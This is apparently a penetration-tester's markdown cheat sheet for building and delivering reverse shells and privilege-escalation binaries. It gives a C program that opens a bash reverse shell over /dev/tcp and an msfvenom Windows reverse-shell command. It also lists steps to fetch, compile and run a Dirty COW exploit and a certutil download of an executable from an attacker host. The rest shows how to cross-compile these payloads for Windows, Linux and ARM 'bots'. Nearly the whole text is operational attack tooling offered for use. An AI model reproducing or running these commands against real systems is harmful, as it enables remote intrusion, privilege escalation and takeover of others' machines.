## 🐚 Want a test shell?

Simple reverse shell in `shell.c`:

```c
#include <stdlib.h>
int main() {
  system("bash -i >& /dev/tcp/YOUR-IP/YOUR-PORT 0>&1");
  return 0;
}
```


### Generate a SYSTEM-level reverse shell:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.195 LPORT=4444 -f exe -o rev.exe
```

```
wget http://<my ip>/dirty.c  
PATH=$PATH:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/lib/gcc/x86_64-linux-gnu/4.8/;export PATH  
gcc -pthread dirty.c -o dirty -lcrypt  
chmod +x dirty  
./dirty password
```

✅ **Runs on:** Windows (64-bit)
```
x86_64-w64-mingw32-gcc adduser.c -o adduser.exe
```

✅ **Runs on:** Linux (64-bit)
```
x86_64-linux-gnu-gcc -static -o ebpf-x86 ebpf.c
```

```
certutil -urlcache -f http://192.168.45.195:8000/local/rev6.exe rev6.exe
```

# 🔧 Cross-Compiling Payloads for Windows & Linux (From Kali)

Use these commands to generate reverse shells, adduser binaries, or privesc tools for both Windows and Linux targets.

---

## 💣 Cross-Compiling for Windows Bots

> Requires: `mingw-w64`

### ✅ 64-bit Windows target:
```
x86_64-w64-mingw32-gcc shell.c -o shell.exe
```

### ✅ 32-bit Windows target:
```
i686-w64-mingw32-gcc shell.c -o shell32.exe
```

### 🧱 Statically linked (recommended):
```
x86_64-w64-mingw32-gcc -static shell.c -o shell.exe
```

---

## 🐧 Cross-Compiling for Linux Bots

> Built-in on Kali with `gcc`; add `gcc-multilib` if needed for 32-bit

### ✅ 64-bit Linux target:
```
x86_64-linux-gnu-gcc -static -o shell-linux shell.c
```

### ✅ 32-bit Linux target:
```
i686-linux-gnu-gcc -m32 -o shell32-firefart firefart_dirtycow.c
```

### Use Pthread
```
gcc -o firefart firefart_dirtycow.c -pthread

```
---

## 🐹 Cross-Compiling for Linux ARM (IoT)

> Requires: `gcc-arm-linux-gnueabi`

```
arm-linux-gnueabi-gcc -static shell.c -o shell-arm
```

---

## 🧪 Pro Tips

- `-static` = no runtime library dependency
- Works well for embedded, Docker, or systems without dev tools
- Test `.exe` in a Windows VM, test Linux binaries in Docker, chroot, or real box

---

## 🧾 Summary Table

| Target OS | Arch   | Command                                               |
| --------- | ------ | ----------------------------------------------------- |
| Windows   | 64-bit | `x86_64-w64-mingw32-gcc shell.c -o shell.exe`         |
| Windows   | 32-bit | `i686-w64-mingw32-gcc shell.c -o shell32.exe`         |
| Linux     | 64-bit | `x86_64-linux-gnu-gcc -static -o shell-linux shell.c` |
| Linux     | 32-bit | `gcc -m32 -static -o shell32-linux shell.c`           |
| Linux     | ARM    | `arm-linux-gnueabi-gcc -static shell.c -o shell-arm`  |

---

## 🛠 Tools to Install (if missing)

```
sudo apt install gcc-multilib mingw-w64 gcc-arm-linux-gnueabi
```

---

